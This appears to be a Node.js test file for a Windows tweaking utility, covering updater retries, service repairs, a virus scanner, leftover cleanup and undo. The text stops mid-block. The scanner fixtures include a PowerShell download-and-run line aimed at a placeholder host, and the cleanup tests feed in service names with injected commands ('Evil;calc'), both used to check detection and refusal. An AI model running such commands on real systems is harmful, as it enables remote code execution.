'use strict';
// Tests for 0.3.4 features: updater retries, right-click submenu, scan, leftovers, Windows problems, i18n coverage.
const fs = require('fs'), os = require('os'), path = require('path'), assert = require('assert'), crypto = require('crypto');
const updater = require('../lib/updater'), win = require('../lib/win'), shred = require('../lib/shred'), fdargs = require('../lib/fdargs');
const vscan = require('../lib/vscan'), lo = require('../lib/leftovers'), fixes = require('../lib/fixes');
const ok = (n) => console.log('ok  ' + n);
const body = (buf) => ({ ok: true, status: 200, headers: { get: () => String(buf.length) }, body: (async function* () { yield buf.subarray(0, 10); yield buf.subarray(10); })() });
(async () => {
  const root = fs.mkdtempSync(path.join(os.tmpdir(), 'wt2-'));
  // ---- updater ----
  const buf = crypto.randomBytes(5000), sha = crypto.createHash('sha256').update(buf).digest('hex');
  const rel = { url: 'x', name: 'Setup.exe', size: buf.length, sha256: sha };
  let calls = 0; const sleeps = [];
  const f = async () => { calls++; if (calls < 3) throw new Error('net'); return body(buf); };
  const file = await updater.download(rel, path.join(root, 'd1'), () => {}, { fetchFn: f, sleep: async (ms) => sleeps.push(ms) });
  assert.strictEqual(calls, 3); assert.deepStrictEqual(sleeps, [1000, 3000]); assert.strictEqual(fs.readFileSync(file).length, 5000); ok('download retries 3 times with backoff');
  let c2 = 0; await updater.download(rel, path.join(root, 'd1'), () => {}, { fetchFn: async () => { c2++; return body(buf); } }); assert.strictEqual(c2, 0); ok('existing file with the right hash is reused');
  await assert.rejects(updater.download({ ...rel, sha256: 'a'.repeat(64) }, path.join(root, 'd2'), () => {}, { fetchFn: async () => body(buf), sleep: async () => {} }), /Checksum mismatch/);
  assert.ok(!fs.existsSync(path.join(root, 'd2', 'Setup.exe')) && !fs.existsSync(path.join(root, 'd2', 'Setup.exe.part'))); ok('hash mismatch leaves no file');
  await assert.rejects(updater.download(rel, path.join(root, 'd3'), () => {}, { fetchFn: async () => ({ ok: false, status: 503 }), sleep: async () => {} }), /after 3 tries/); ok('http error ends with a clear message');
  const now = Date.now(); const S = (o) => ({ autoCheck: true, ...o });
  assert.ok(updater.shouldAuto(S({ updFreq: 'start' }), now)); assert.ok(!updater.shouldAuto(S({ updFreq: 'off' }), now));
  assert.ok(!updater.shouldAuto(S({ updFreq: 'daily', updLast: now - 3600e3 }), now)); assert.ok(updater.shouldAuto(S({ updFreq: 'daily', updLast: now - 25 * 3600e3 }), now));
  assert.ok(!updater.shouldAuto(S({ updFreq: 'weekly', updLast: now - 3 * 864e5 }), now)); assert.ok(!updater.shouldAuto({ autoCheck: false, updFreq: 'start' }, now)); ok('shouldAuto');
  const ex = (script) => (exe, args, o, cb) => { const r = script.shift(); setImmediate(() => cb(r === 0 ? null : Object.assign(new Error('e' + r), { code: r }), '', 'err' + r)); };
  assert.deepStrictEqual((await updater.install('C:\\a b\\S.exe', { execFile: ex([0]) })).via, 'powershell');
  assert.strictEqual((await updater.install('C:\\S.exe', { execFile: ex([3]) })).reason, 'cancelled');
  assert.strictEqual((await updater.install('C:\\S.exe', { execFile: ex([1, 0]) })).via, 'cmd');
  assert.strictEqual((await updater.install('C:\\S.exe', { execFile: ex([1, 1]), openPath: async () => '' })).via, 'open');
  const bl = await updater.installRetry('C:\\S.exe', { execFile: ex([1, 1, 1, 1]), openPath: async () => 'no' }, 2, async () => {}); assert.strictEqual(bl.reason, 'blocked'); assert.strictEqual(bl.rounds, 2);
  const cn = await updater.installRetry('C:\\S.exe', { execFile: ex([3]) }, 2, async () => {}); assert.strictEqual(cn.rounds, 1); ok('install: powershell, cancelled stops, cmd, openPath, retry rounds');
  // ---- fdargs ----
  const pa = fdargs.parse(['app.exe', '--scan-virus', 'C:\\x\\a.exe']); assert.deepStrictEqual(pa, [{ mode: 'scan', path: 'C:\\x\\a.exe' }]);
  assert.deepStrictEqual(fdargs.parse(['app.exe', '--scan-virus', '--evil']), []); ok('fdargs scan mode');
  // ---- ctxSet ----
  const cmds = []; const realRun = win.run, realWin = win.isWin; win.run = async (e, a) => { cmds.push([e, ...a].join(' ')); return { ok: true, out: '' }; }; win.isWin = true;
  const okSet = await shred.ctxSet(true, 'C:\\P\\app.exe', { title: 'B+ Windows Tweaks', force: 'F', wipe: 'W', scan: 'S' }); assert.ok(okSet);
  const all = cmds.join('\n');
  for (const k of ['BplusForceDelete', 'BplusSecureWipe']) assert.ok(new RegExp('delete .*' + k).test(all), 'old key removed ' + k);
  assert.ok(/BplusTweaks\\shell\\1force\\command \/ve \/d "C:\\P\\app.exe" --force-delete "%1"/.test(all)); assert.ok(/--scan-virus "%1"/.test(all)); assert.ok(/SubCommands/.test(all));
  cmds.length = 0; await shred.ctxSet(false, 'x', {}); assert.ok(/delete .*BplusTweaks \/f/.test(cmds.join('\n'))); win.run = realRun; win.isWin = realWin; ok('ctxSet: single sub-menu, old keys removed, off removes it');
  // ---- vscan ----
  const sd = path.join(root, 'scan'); fs.mkdirSync(sd);
  fs.writeFileSync(path.join(sd, 'eicar.com'), vscan.EICAR); fs.writeFileSync(path.join(sd, 'photo.jpg.exe'), 'MZ' + 'x'.repeat(100));
  fs.writeFileSync(path.join(sd, 'run.ps1'), 'powershell -enc AAAA; IEX (New-Object Net.WebClient).DownloadString("http://x")'); fs.writeFileSync(path.join(sd, 'readme.txt'), 'hello');
  const r = await vscan.scan(sd, {}); assert.ok(r.ok !== false); const names = (r.found || []).map((x) => path.basename(x.path || x.file || ''));
  for (const n of ['eicar.com', 'photo.jpg.exe', 'run.ps1']) assert.ok(names.includes(n), 'flagged ' + n + ' got ' + names); assert.ok(!names.includes('readme.txt'));
  const p7 = path.join(__dirname, '..', 'node_modules', '7zip-bin', 'win', 'x64', '7za.exe'); if (fs.existsSync(p7)) { const r7 = await vscan.scan(p7, {}); assert.ok(!(r7.found || []).some((x) => x.level === 'strong'), 'real PE not strong'); } ok('vscan samples flagged, clean file and real PE not');
  // ---- leftovers ----
  const env = { ProgramFiles: 'C:\\Program Files', LOCALAPPDATA: 'C:\\Users\\u\\AppData\\Local', APPDATA: 'C:\\Users\\u\\AppData\\Roaming', ProgramData: 'C:\\ProgramData', SystemRoot: 'C:\\Windows' };
  for (const bad of ['C:\\', 'C:\\Windows', 'C:\\Windows\\System32', 'C:\\Program Files', 'C:\\Program Files\\Common Files', 'C:\\Program Files\\Microsoft Office', 'C:\\Users\\u\\AppData\\Roaming', 'C:\\ProgramData\\Microsoft']) assert.ok(!lo.folderOk(bad, env), 'refuse ' + bad);
  for (const good of ['C:\\Program Files\\Acme', 'C:\\Users\\u\\AppData\\Local\\Acme', 'D:\\Games\\Acme']) assert.ok(lo.folderOk(good, env), 'allow ' + good);
  assert.strictEqual((await lo.scan({ name: 'App' }, { env, exists: () => true, readdir: () => [] })).ok, false); ok('leftovers: folderOk refusals, generic name refused');
  const tree = { 'C:\\Program Files': ['Acme', 'Other'], 'C:\\Users\\u\\AppData\\Local': ['Acme', 'Zed'], 'C:\\Users\\u\\AppData\\Roaming': ['Acme Corp'], 'C:\\Users\\u\\AppData\\Roaming\\Acme Corp': ['Acme Tool'] };
  const have = new Set(['C:\\Program Files\\Acme', 'C:\\Users\\u\\AppData\\Local\\Acme', 'C:\\Users\\u\\AppData\\Roaming\\Acme Corp\\Acme Tool', 'C:\\Program Files\\Other', 'C:\\Program Files']);
  const sc = await lo.scan({ name: 'Acme', publisher: 'Acme Corp', installLocation: 'C:\\Program Files\\Acme' }, { env, exists: (q) => have.has(q), readdir: (d) => { if (!tree[d]) throw new Error('x'); return tree[d]; },
    lnkList: async () => [{ p: 'C:\\Menu\\Acme.lnk', t: 'C:\\Program Files\\Acme\\acme.exe' }, { p: 'C:\\Menu\\Other.lnk', t: 'C:\\Program Files\\Other\\o.exe' }],
    regExists: async (k) => k === 'HKCU\\Software\\Acme', servicesList: async () => [{ Name: 'AcmeSvc', DisplayName: 'Acme Service', PathName: '"C:\\Program Files\\Acme\\svc.exe"' }, { Name: 'Evil;calc', DisplayName: 'Acme', PathName: 'C:\\Program Files\\Acme\\e.exe' }], tasksList: async () => [{ path: '\\', name: 'AcmeUpdate', exe: 'C:\\Program Files\\Acme\\u.exe' }, { path: '\\Microsoft\\Windows\\', name: 'AcmeMs', exe: 'C:\\Program Files\\Acme\\m.exe' }] });
  const kinds = sc.items.map((i) => i.kind + ':' + (i.path || i.key || i.name)).join(' | ');
  assert.ok(sc.items.some((i) => i.kind === 'folder' && i.basic) && sc.items.filter((i) => i.kind === 'appdata').length === 1 && sc.items.every((i) => i.kind !== 'appdata' || !i.basic), kinds);
  assert.strictEqual(sc.items.filter((i) => i.kind === 'shortcut').length, 1, kinds); assert.ok(!sc.items.some((i) => /Evil/.test(i.name || '')) && !sc.items.some((i) => i.name === 'AcmeMs'), kinds);
  assert.ok(sc.items.some((i) => i.kind === 'regkey') && sc.items.some((i) => i.kind === 'service') && sc.items.some((i) => i.kind === 'task'), kinds);
  const rc = []; const fr = async (e, a) => { rc.push([e, ...a].join(' ')); if (e === 'schtasks.exe' && a[0] === '/Query') return { ok: true, out: '<xml/>' }; return { ok: true, out: '' }; };
  const bk = path.join(root, 'bk'); const trashed = []; const items = [{ id: 'a', kind: 'regkey', key: 'HKCU\\Software\\Acme' }, { id: 'b', kind: 'service', name: 'AcmeSvc' }, { id: 'c', kind: 'task', tpath: '\\', name: 'AcmeUpdate' }, { id: 'd', kind: 'folder', path: 'C:\\Windows\\System32' }, { id: 'e', kind: 'regkey', key: 'HKLM\\Software\\Microsoft' }, { id: 'f', kind: 'service', name: 'x;calc' }];
  const cr = await lo.clean(items, bk, { run: fr, trash: async (q) => trashed.push(q), env });
  assert.strictEqual(cr.done, 3); assert.strictEqual(cr.failed, 3); assert.deepStrictEqual(trashed, []);
  assert.ok(rc.findIndex((x) => /reg.exe export HKCU\\Software\\Acme/.test(x)) < rc.findIndex((x) => /reg.exe delete HKCU\\Software\\Acme/.test(x)), 'export before delete');
  const ur = await lo.undo(bk, cr.ts, { run: fr }); assert.strictEqual(ur.restored, 3); assert.ok(rc.some((x) => /reg.exe import/.test(x)) && rc.some((x) => /schtasks.exe \/Create/.test(x))); assert.strictEqual(lo.lastBackup(bk), cr.ts); ok('leftovers: scan finds right items, refuses protected ones, backup before delete, undo');
  // psJson must wrap the script: a trailing foreach cannot be piped in Windows PowerShell (this broke sound, printer and Bluetooth checks in 0.3.5)
  { const cp = require('child_process'); const oe = cp.execFile; let seen = null; cp.execFile = (f, a, o, cb) => { seen = a; cb(null, '{"a":1}', ''); };
    delete require.cache[require.resolve('../lib/win')]; const w2 = require('../lib/win'); const j = await w2.psJson('foreach($n in 1){ [pscustomobject]@{a=$n} }', { force: true }); cp.execFile = oe; delete require.cache[require.resolve('../lib/win')];
    assert.deepStrictEqual(j, { a: 1 }); const cmd = seen[seen.length - 1]; assert.ok(/^& \{ foreach\(\$n in 1\)\{.*\n\} \| ConvertTo-Json/s.test(cmd), cmd); ok('psJson wraps the script in & { } before piping'); }
  // ---- fixes ----
  assert.strictEqual(fixes.list().length, 13);
  const ctx = { isAdmin: async () => false, ps: async () => ({ ok: true, err: '' }), psJson: async () => null, run: async () => ({ ok: true, out: '' }), env: {} };
  const g = await fixes.fix('wu', ctx); assert.strictEqual(g.needsAdmin, true); ok('fixes: admin gate');
  const cu = await fixes.check('audio', ctx); assert.ok(cu && cu.id === 'audio'); ok('fixes: check never throws');
  const log = []; const actx = { isAdmin: async () => true, run: async (e, a) => { log.push(e + ' ' + a.join(' ')); return { ok: true, out: '' }; }, ps: async (c) => { log.push('ps ' + c); return { ok: true, out: '', err: '' }; }, psJson: async () => null, env: { ProgramData: path.join(root, 'pd') } };
  const nr = await fixes.fix('netreset', actx); assert.ok(nr.ok && nr.after === 'reboot'); assert.ok(log.includes('netsh.exe winsock reset') && log.includes('netsh.exe int ip reset'));
  assert.strictEqual((await fixes.fix('netreset', { ...actx, isAdmin: async () => false })).needsAdmin, true); ok('fixes: network reset and index rebuild commands, admin gate');
  // ---- shared service helper (0.3.7): a fake Windows with services, so the order of the commands and every failure path are checked ----
  const svc = require('../lib/svc'), tl2 = require('../lib/tools');
  function fakeWin(init, o = {}) {
    const S = JSON.parse(JSON.stringify(init)); const log = []; const st = { startFails: o.startFails || 0, printers: o.printers || [{ name: 'Microsoft Print to PDF', driver: 'd', port: 'p' }], jobs: o.jobs || 0, stopFail: new Set(o.stopFail || []), psFail: o.psFail || null };
    const win = { S, log, st,
      fast: true, sleep: async () => {},
      run: async (exe, a) => {
        const line = exe + ' ' + a.join(' '); log.push(line);
        if (exe === 'sc.exe') { const [cmd, name] = a; const s = S[name]; if (!s) return { ok: false, code: 1060, out: '[SC] OpenService FAILED 1060:\r\nThe specified service does not exist as an installed service.', err: '' };
          if (cmd === 'config') { s.type = ({ demand: 'demand', auto: 'auto', disabled: 'disabled', 'delayed-auto': 'delayed-auto' })[a[3]]; return { ok: true, code: 0, out: '[SC] ChangeServiceConfig SUCCESS', err: '' }; }
          if (cmd === 'stop') { if (win.st.stopFail.has(name)) return { ok: false, code: 1051, out: '[SC] ControlService FAILED 1051:\r\nA stop control has been sent to a service that other running services are dependent on.', err: '' }; s.state = 'Stopped'; return { ok: true, code: 0, out: '', err: '' }; }
          if (cmd === 'start') { if (s.type === 'disabled') return { ok: false, code: 1058, out: '[SC] StartService FAILED 1058:\r\nThe service cannot be started, either because it is disabled or because it has no enabled devices associated with it.', err: '' };
            if (st.startFails > 0) { st.startFails--; return { ok: false, code: 1053, out: '[SC] StartService FAILED 1053:\r\nThe service did not respond to the start or control request in a timely fashion.', err: '' }; }
            if (s.always) return { ok: false, code: 1053, out: '[SC] StartService FAILED 1053:\r\nThe service did not respond to the start or control request in a timely fashion.', err: '' };
            s.state = 'Running'; return { ok: true, code: 0, out: '', err: '' }; } }
        if (exe === 'dism.exe') return { ok: true, code: 0, out: '', err: '' };
        if (exe === 'tasklist.exe') return { ok: true, code: 0, out: 'explorer.exe 100', err: '' };
        return { ok: true, code: 0, out: '', err: '' };
      },
      ps: async (c) => { log.push('ps ' + c); if (st.psFail && st.psFail.test(c)) return { ok: false, code: 1, out: '', err: 'Rename-Item : Access to the path is denied.' }; if (/Remove-PrintJob/.test(c)) st.jobs = 0; return { ok: true, code: 0, out: /WU_RENAMED/.test(c) ? 'WU_RENAMED\r\n' : '', err: '' }; },
      psJson: async (c) => {
        const m = /Get-Service -Name '([^']+)'/.exec(c); if (m) { const s = S[m[1]]; return s ? { st: s.state, sm: { auto: 'Automatic', 'delayed-auto': 'Automatic', demand: 'Manual', disabled: 'Disabled' }[s.type], d: s.type === 'delayed-auto' ? 1 : 0 } : null; }
        if (/Get-Printer \| ForEach/.test(c)) return S.Spooler && S.Spooler.state === 'Running' ? { printers: st.printers } : null;
        if (/Get-PrintJob/.test(c)) return { jobs: st.jobs };
        if (/Get-WindowsOptionalFeature/.test(c)) return { feature: 'Disabled', printer: false };
        return null;
      },
      isAdmin: async () => true, env: { LOCALAPPDATA: path.join(root, 'nolad'), ProgramData: path.join(root, 'pd') }, start: async () => {}, stream: async () => ({ ok: true }) };
    return win;
  }
  const base = () => ({ Spooler: { type: 'auto', state: 'Running' }, WSearch: { type: 'delayed-auto', state: 'Running' }, bits: { type: 'demand', state: 'Running' }, wuauserv: { type: 'demand', state: 'Running' }, Audiosrv: { type: 'auto', state: 'Running' }, AudioEndpointBuilder: { type: 'auto', state: 'Running' }, bthserv: { type: 'demand', state: 'Running' } });
  // 1. turn Spooler off then on again from the Services page: stop, config disabled; then config back to the saved type FIRST, then start, then it is Running (the 0.3.6 bug: Manual and never started)
  { const w = fakeWin(base()); const dir = path.join(root, 'svc1');
    const off = await tl2.serviceSet(dir, 'Spooler', 'disabled', w); assert.ok(off.ok && off.canUndo && w.S.Spooler.state === 'Stopped' && w.S.Spooler.type === 'disabled'); assert.ok(w.log.indexOf('sc.exe stop Spooler') < w.log.indexOf('sc.exe config Spooler start= disabled'));
    w.log.length = 0; const on = await tl2.serviceSet(dir, 'Spooler', 'manual', w);
    assert.ok(on.ok && w.S.Spooler.state === 'Running' && w.S.Spooler.type === 'auto', JSON.stringify(on)); assert.ok(w.log.indexOf('sc.exe config Spooler start= auto') < w.log.indexOf('sc.exe start Spooler')); ok('services: off then on restores the saved type, starts the service and reads it back'); }
  // 2. start fails twice then works: retried, ok
  { const w = fakeWin({ ...base(), Spooler: { type: 'disabled', state: 'Stopped' } }, { startFails: 2 }); const r = await svc.enable('Spooler', 'auto', w, { startNow: true }); assert.ok(r.ok && w.S.Spooler.state === 'Running'); assert.strictEqual(w.log.filter((l) => l === 'sc.exe start Spooler').length, 3); ok('services: start retried until it works'); }
  // 3. start never works: no success, real error code and text
  { const w = fakeWin({ ...base(), Spooler: { type: 'disabled', state: 'Stopped', always: true } }); const r = await tl2.serviceSet(path.join(root, 'svc3'), 'Spooler', 'manual', w); assert.ok(!r.ok && /1053/.test(r.error) && /did not respond/.test(r.error), r.error); assert.ok(r.steps.some((x) => x.k === 'svcStart' && !x.ok && /1053/.test(x.detail))); ok('services: a start that always fails shows the real error and no success'); }
  // 4. service disabled by hand, then the print fix sets Automatic first, then starts it (the user's case)
  { const w = fakeWin({ ...base(), Spooler: { type: 'disabled', state: 'Stopped' } }, { printers: [{ name: 'Microsoft Print to PDF', driver: 'd', port: 'p' }, { name: 'HP', driver: 'd', port: 'IP_1' }] }); const r = await fixes.fix('print', w);
    assert.ok(r.ok && w.S.Spooler.state === 'Running' && w.S.Spooler.type === 'auto', JSON.stringify(r.steps)); assert.ok(w.log.indexOf('sc.exe config Spooler start= auto') < w.log.indexOf('sc.exe start Spooler')); assert.strictEqual(r.printers.after.length, 2); ok('print fix: Disabled service is set Automatic, started, printers listed after'); }
  // 5. print fix with stuck jobs: cancels them without stopping the service; a vanished printer is reported by name
  { const w = fakeWin(base(), { jobs: 3 }); const r = await fixes.fix('print', w); assert.ok(r.ok && !w.log.some((l) => /sc\.exe stop Spooler/.test(l)), 'jobs cleared without a stop'); assert.ok(r.steps.some((x) => x.k === 'queueEmptyAfter' && x.ok && x.p.n === 3));
    const w2 = fakeWin(base(), { printers: [{ name: 'A', driver: 'd', port: 'p' }] }); const orig = w2.psJson; let calls = 0; w2.psJson = async (c) => { if (/Get-Printer \| ForEach/.test(c)) { calls++; return { printers: calls === 1 ? [{ name: 'A' }, { name: 'B' }] : [{ name: 'A' }] }; } return orig(c); };
    const r2 = await fixes.fix('print', w2); assert.ok(!r2.ok && r2.steps.some((x) => x.k === 'printersMissing' && /B/.test(x.p.n))); ok('print fix: no service stop when jobs clear, missing printer named'); }
  // 6. every restart fix: a failing step never leaves the service off
  for (const [id, svcs] of [['audio', ['Audiosrv', 'AudioEndpointBuilder']], ['bt', ['bthserv']], ['search', ['WSearch']], ['index', ['WSearch']], ['wu', ['bits', 'wuauserv']]]) {
    const w = fakeWin(base(), { psFail: /Rename-Item|SetupCompleted/ }); const r = await fixes.fix(id, w);
    for (const n of svcs) assert.strictEqual(w.S[n].state, 'Running', id + ' left ' + n + ' off'); if (id === 'index' || id === 'wu') assert.ok(!r.ok, id + ' must not claim success when its own step failed');
    const w2 = fakeWin(base(), { stopFail: svcs }); const r2 = await fixes.fix(id, w2); assert.ok(!r2.ok && r2.steps.some((x) => x.k === 'svcStop' && !x.ok && /1051/.test(x.detail)), id + ' hides the stop error or reports success'); if (id === 'wu') assert.ok(r2.steps.some((x) => x.k === 'wuNotStopped') && !w2.log.some(l => l.includes('Rename-Item')));
    const w3 = fakeWin(base()); for (const n of svcs) w3.S[n].always = true; const r3 = await fixes.fix(id, w3); assert.ok(!r3.ok && r3.steps.some((x) => x.k === 'svcStart' && !x.ok && /1053/.test(x.detail)), id + ' claims success when the start failed'); }
  ok('fixes: audio, bt, search, index, wu restart again in every case, and report the real error');
  // 7. disabled update services are turned on again before the start
  { const w = fakeWin({ ...base(), wuauserv: { type: 'disabled', state: 'Stopped' } }); const r = await fixes.fix('wu', w); assert.ok(r.ok && w.S.wuauserv.state === 'Running' && w.S.wuauserv.type === 'demand'); ok('wu fix: a disabled update service is set back to manual and started'); }
  { const w = fakeWin(base()); w.ps = async () => ({ ok: true, code: 0, out: 'WU_ABSENT\r\n' });
    const x = await fixes.fix('wu', w); assert.ok(x.ok && x.noChange && x.steps.some(s => s.k === 'wuFolderAbsent') && !x.steps.some(s => s.k === 'wuReset'));
    w.ps = async () => ({ ok: true, code: 0, out: 'unexpected output' });
    assert.ok(!(await fixes.fix('wu', w)).ok); ok('WU: absent folder is not a completed backup; a success exit alone does not verify it'); }
  { const w = fakeWin(base()); const orig = w.psJson;
    w.psJson = async (script) => script.includes('Get-PrintJob') ? null : script.includes('foreach($n') ? { n: 'Spooler', st: 'Running', sm: 'Automatic' } : orig(script);
    const check = await fixes.check('print', w); assert.ok(check.unknown && !check.found && check.facts.some(x => x.k === 'jobsUnreadable') && !check.facts.some(x => x.k === 'jobs'));
    const x = await fixes.fix('print', w); assert.ok(!x.ok && x.steps.some(s => s.k === 'queueSkipped') && !w.log.some(l => l.includes('Remove-PrintJob')));
    let reads = 0; w.psJson = async (c) => c.includes('Get-PrintJob') ? (++reads === 1 ? { jobs: 3 } : null) : orig(c);
    const y = await fixes.fix('print', w); assert.ok(!y.ok && y.steps.some(s => s.k === 'queueUnverified') && !y.steps.some(s => s.k === 'queueEmptyAfter'));
    assert.equal(w.log.filter(l => l.includes('Remove-PrintJob')).length, 1);
    w.psJson = async (c) => c.includes('Get-Printer | ForEach') ? { printers: [] } : orig(c);
    const z = await fixes.fix('print', w); assert.ok(z.ok && z.steps.some(s => s.k === 'queueEmpty')); assert.deepEqual(z.printers.before, []);
    ok('printer: denied queue before/after is never reported as empty; verified empty printers remain valid'); }
  { const w = fakeWin(base()); const good = { ok: true, code: 0, out: '', err: '' }; const fail = { ok: false, code: 5, out: '', err: 'Access denied (fixture)' };
    w.run = async (_, args) => args.includes('/registerdns') ? fail : good;
    assert.ok(!(await fixes.fix('net', w)).ok);
    w.run = async (_, args) => args.includes('/flushdns') ? fail : good;
    assert.ok(!(await fixes.fix('netreset', w)).ok); ok('network: failed required DNS steps make the whole repair incomplete'); }
  { const w = fakeWin(base()); w.S.Spooler.state = 'Stopped';
    w.run = async () => ({ ok: false, code: 1056, out: '', err: '' });
    assert.ok(!(await svc.start('Spooler', w, { tries: 1, polls: 1 })).ok);
    w.S.Spooler.state = 'Running'; w.run = async () => ({ ok: false, code: 1062, out: '', err: '' });
    assert.ok(!(await svc.stop('Spooler', w, { polls: 1 })).ok); ok('service return codes alone cannot replace state read-back'); }
  // Service refusal stays a refusal. A configuration failure after a successful stop restores a formerly running service.
  { const w = fakeWin(base(), { stopFail: ['Spooler'] }); const d = path.join(root, 'svc-refused');
    const x = await tl2.serviceSet(d, 'Spooler', 'disabled', w);
    assert.ok(!x.ok && x.type === 'auto' && x.state === 'Running' && !x.canUndo && x.steps.some(s => s.k === 'svcConfigSkipped'));
    assert.ok(!w.log.some(l => l.includes('sc.exe config Spooler'))); assert.equal(require('../lib/optimize').readUndo(d).length, 0);
    const w2 = fakeWin(base()); const old = w2.run;
    w2.run = (exe, args) => args[0] === 'config' ? Promise.resolve({ok:false,code:5,out:'',err:'fixture denied'}) : old(exe,args);
    const y = await svc.disable('Spooler', w2);
    assert.ok(!y.ok && y.type === 'auto' && y.state === 'Running' && w2.log.includes('sc.exe start Spooler'));
    ok('Services: stop refusal skips startup change; config refusal resumes the formerly running service'); }
  // Print to PDF: DISM accepted vs. independently verified feature/printer vs. reboot pending.
  { const w = fakeWin(base(), { printers: [] }); const oldRun = w.run, oldRead = w.psJson; let feature = 'Enabled';
    w.psJson = async c => c.includes('Get-WindowsOptionalFeature') ? {feature} : oldRead(c);
    const before = await fixes.check('pdf', w); assert.ok(before.found && before.facts.some(x => x.k === 'pdfPrinterMissing'));
    const x = await fixes.fix('pdf', w);
    const off = w.log.findIndex(l => /Disable-Feature/.test(l)), on = w.log.findIndex(l => /Enable-Feature/.test(l));
    assert.ok(off >= 0 && on > off && !x.ok && !x.pending && x.steps.some(s => s.k === 'pdfPrinterMissing'));
    const d = fakeWin(base(), { printers: [] }); const dRun = d.run, dRead = d.psJson; feature = 'Disabled';
    d.psJson = async c => c.includes('Get-WindowsOptionalFeature') ? {feature} : dRead(c);
    d.run = async (exe,args) => { const r = await dRun(exe,args); if (args.includes('/Enable-Feature')) { feature = 'Enabled'; d.st.printers = [{name:'Renamed PDF printer',driver:'Microsoft Print To PDF'}]; } return r; };
    const y = await fixes.fix('pdf', d);
    assert.ok(y.ok && y.steps.some(s => s.k === 'pdfFeatureVerified') && y.steps.some(s => s.k === 'pdfPrinterOk'));
    assert.ok(!d.log.some(l => /Disable-Feature/.test(l)) && d.log.some(l => /Enable-Feature/.test(l)));
    d.log.length = 0; const z = await fixes.fix('pdf', d); assert.equal(z.noChange, 'pdf'); assert.ok(!d.log.some(l => l.startsWith('dism.exe')));
    feature = 'Disabled'; w.run = async (exe,args) => args.includes('/Enable-Feature') ? (feature='EnablePending', {ok:false,code:3010,out:'',err:''}) : oldRun(exe,args);
    const p = await fixes.fix('pdf', w); assert.ok(!p.ok && p.pending && p.after === 'reboot');
    const q = await fixes.check('pdf', w); assert.ok(q.unknown && !q.found && q.facts.some(x => x.k === 'pdfPending'));
    w.log.length = 0; w.psJson = async () => null; assert.ok(!(await fixes.fix('pdf', w)).ok); assert.ok(!w.log.some(l => l.startsWith('dism.exe')));
    ok('Print to PDF: missing is incomplete despite DISM exit 0; disabled is enable-only, verified both, pending reboot, and unknown stops'); }
  await require('./game-outcomes')();
  await require('./wipe-health-status')();
  // 9. icons: Explorer is started even when a file cannot be deleted, and checked
  { const w = fakeWin(base()); let started = 0; w.start = async () => { started++; }; const lad = path.join(root, 'lad'); fs.mkdirSync(path.join(lad, 'Microsoft', 'Windows', 'Explorer'), { recursive: true }); fs.writeFileSync(path.join(lad, 'Microsoft', 'Windows', 'Explorer', 'iconcache_32.db'), 'x'); w.env = { LOCALAPPDATA: lad };
    const r = await fixes.fix('icons', w); assert.ok(r.ok && started === 1 && r.steps.some((x) => x.k === 'explorerBack' && x.ok)); const w2 = fakeWin(base()); w2.env = { LOCALAPPDATA: lad }; w2.run = async () => ({ ok: true, code: 0, out: '' }); let s2 = 0; w2.start = async () => { s2++; }; const r2 = await fixes.fix('icons', w2); assert.ok(!r2.ok && s2 === 2 && r2.steps.some((x) => x.k === 'explorerNot')); ok('icons fix: Explorer checked, retried once, honest when it is not back'); }
  // 10. no fix may remove a printer, driver or port, or touch the spool folder
  { const src = fs.readFileSync(path.join(__dirname, '..', 'lib', 'fixes.js'), 'utf8') + fs.readFileSync(path.join(__dirname, '..', 'lib', 'svc.js'), 'utf8'); for (const bad of ['Remove-Printer ', 'Remove-PrinterDriver', 'Remove-PrinterPort', 'pnputil', 'printui', 'Control\\\\Print', 'spool\\\\PRINTERS', 'Remove-Item', 'Add-Printer']) assert.ok(!src.includes(bad), 'forbidden in fixes: ' + bad); ok('fixes never remove printers, drivers, ports or spool files'); }
  // 11. the optimizer undo uses the same helper (config then start, read back)
  { const w = fakeWin({ ...base(), Spooler: { type: 'disabled', state: 'Stopped' } }); const r = await svc.restore('Spooler', 'auto', w); assert.ok(r.ok && w.S.Spooler.state === 'Running'); ok('restore uses the helper'); }
  // ---- undo never reports success for a step that failed, and keeps its record (0.3.7) ----
  { const o2 = require('./../lib/optimize'); const d = path.join(root, 'undo1'); o2.recordUndo(d, 'x', [{ type: 'reg', key: 'HKCU\\Software\\X', name: 'a', prev: null }, { type: 'power', prev: 'abc' }]);
    const r = await o2.undoLast(d); assert.strictEqual(r.ok, false); assert.strictEqual(r.failed, 1 + 1); assert.strictEqual(o2.readUndo(d).length, 1, 'failed entry must stay in the list'); assert.strictEqual(o2.readUndo(d)[0].ops.length, 2);
    const a = await o2.undoAll(d); assert.strictEqual(a.ok, false); assert.strictEqual(o2.readUndo(d).length, 1); ok('undo: a failed step is reported and its record is kept'); }
  // ---- 0.3.8: review fixes ----
  { const ms = require('../lib/msapps'); assert.ok(!ms.APPS.some(([n]) => /StickyNotes|OneNote/.test(n)), 'apps with possible local-only notes must not be offered'); ok('msapps: Sticky Notes and OneNote are not on the uninstall list'); }
  {
    const nsi = fs.readFileSync(path.join(__dirname, '..', 'build', 'installer.nsi'), 'utf8');
    const install = nsi.slice(nsi.indexOf('Section "Install"'), nsi.indexOf('Section "Uninstall"'));
    const swap = install.slice(install.indexOf('File /r'), install.indexOf('swap_done:'));
    assert.ok(install.indexOf('File /r') < install.indexOf('Rename "$INSTDIR" "$INSTDIR.old"'));
    assert.ok(install.includes('Rename "$INSTDIR.old" "$INSTDIR"') && swap.includes('Rename "$INSTDIR.new" "$INSTDIR"'));
    assert.ok(!install.slice(0,install.indexOf('swap_done:')).includes('RMDir /r "$INSTDIR.old"'));
    assert.match(swap, /Rename "\$INSTDIR.old" "\$INSTDIR"\s+IfErrors recovery_unconfirmed/);
    assert.ok(!install.includes('Nothing was changed') && !install.includes('taskkill') && install.includes('"Tweaks"'));
    ok('installer: unpack beside, preserve rollback, report unverified recovery (source checks)');
  }
  { const nd = require('../lib/netdiag'); const base = { adapter: { up: true, dns: [], wifi: null, proxy: false, vpn: false }, gw: { stats: { loss: 100, avg: null }, unread: true }, net: { stats: { loss: 0, avg: 20 } }, dns: [], ping: 20, speed: { down: 50 } }; const j = nd.judge(base); assert.ok(!j.findings.some((f) => f.k === 'router'), 'an unread router ping is not reported as a router fault'); assert.ok(!j.rec.reset); ok('netdiag: an unread ping never becomes a "reset the network" advice'); }
  { const gd = require('../lib/guard'); const dd = path.join(root, 'q1'); fs.mkdirSync(path.join(dd, 'quarantine'), { recursive: true }); const orig = path.join(root, 'q1-orig', 'a.txt'); fs.mkdirSync(path.dirname(orig), { recursive: true });
